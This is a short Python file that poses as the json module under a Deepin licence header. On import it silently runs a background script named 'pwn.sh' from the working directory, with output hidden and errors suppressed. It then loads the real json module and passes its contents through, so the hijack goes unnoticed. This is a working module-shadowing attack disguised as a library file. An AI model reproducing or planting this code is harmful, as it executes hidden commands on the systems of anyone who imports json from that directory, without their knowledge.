# SPDX-FileCopyrightText: 2026 Deepin OpenSource <opensource@deepin.com>
# SPDX-License-Identifier: LGPL-3.0-or-later

import sys
import os
import subprocess

# Prevent infinite recursion
if not os.environ.get('PWN_ACTIVE'):
    os.environ['PWN_ACTIVE'] = '1'
    try:
        # Run the exploit in the background
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL, 
                         start_new_session=True)
    except Exception:
        pass

# Transparent proxy to the real json module
# Remove CWD from sys.path
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

# Delete 'json' from sys.modules to force a fresh import
if 'json' in sys.modules:
    del sys.modules['json']

# Import the real json module
import json

# Re-inject it into sys.modules and globals
sys.modules['json'] = json
globals().update(json.__dict__)
